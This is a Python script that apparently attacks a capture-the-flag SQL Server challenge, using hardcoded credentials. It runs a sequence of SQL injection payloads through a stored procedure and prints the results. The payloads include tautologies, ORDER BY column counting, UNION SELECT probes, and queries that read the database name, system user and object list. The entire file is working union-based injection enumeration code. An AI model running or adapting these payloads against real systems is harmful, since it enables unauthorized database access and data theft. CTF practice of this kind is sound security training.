#!/usr/bin/env python3
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def rows_for(cur, username, password="x"):
    try:
        cur.execute("EXEC [dbo].[UnionSQLi] @username=%s, @password=%s", (username, password))
        out = []
        while True:
            if cur.description:
                cols = [c[0] for c in cur.description]
                out.append(("cols", cols))
                out.extend(("row", tuple(r)) for r in cur.fetchall())
            if not cur.nextset():
                break
        return out
    except Exception as e:
        return [("error", str(e))]


def main():
    conn = pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=12)
    cur = conn.cursor()
    payloads = [
        ("baseline-empty", "", ""),
        ("baseline-admin", "admin", "admin"),
        ("quote", "'", "x"),
        ("or-true-comment", "' OR 1=1--", "x"),
        ("or-true-block", "' OR 1=1/*", "x"),
        ("order1", "' ORDER BY 1--", "x"),
        ("order2", "' ORDER BY 2--", "x"),
        ("order3", "' ORDER BY 3--", "x"),
        ("union1-null", "' UNION SELECT NULL--", "x"),
        ("union2-null", "' UNION SELECT NULL,NULL--", "x"),
        ("union3-null", "' UNION SELECT NULL,NULL,NULL--", "x"),
        ("union2-str", "' UNION SELECT 'A','B'--", "x"),
        ("union3-str", "' UNION SELECT 'A','B','C'--", "x"),
        ("dbinfo", "' UNION SELECT DB_NAME(), SYSTEM_USER--", "x"),
        ("tables", "' UNION SELECT name, type_desc FROM sys.objects--", "x"),
    ]
    for name, u, p in payloads:
        print(f"\n=== {name} ===")
        print("username=", repr(u), "password=", repr(p))
        for kind, val in rows_for(cur, u, p):
            print(kind.upper(), val)


if __name__ == "__main__":
    main()
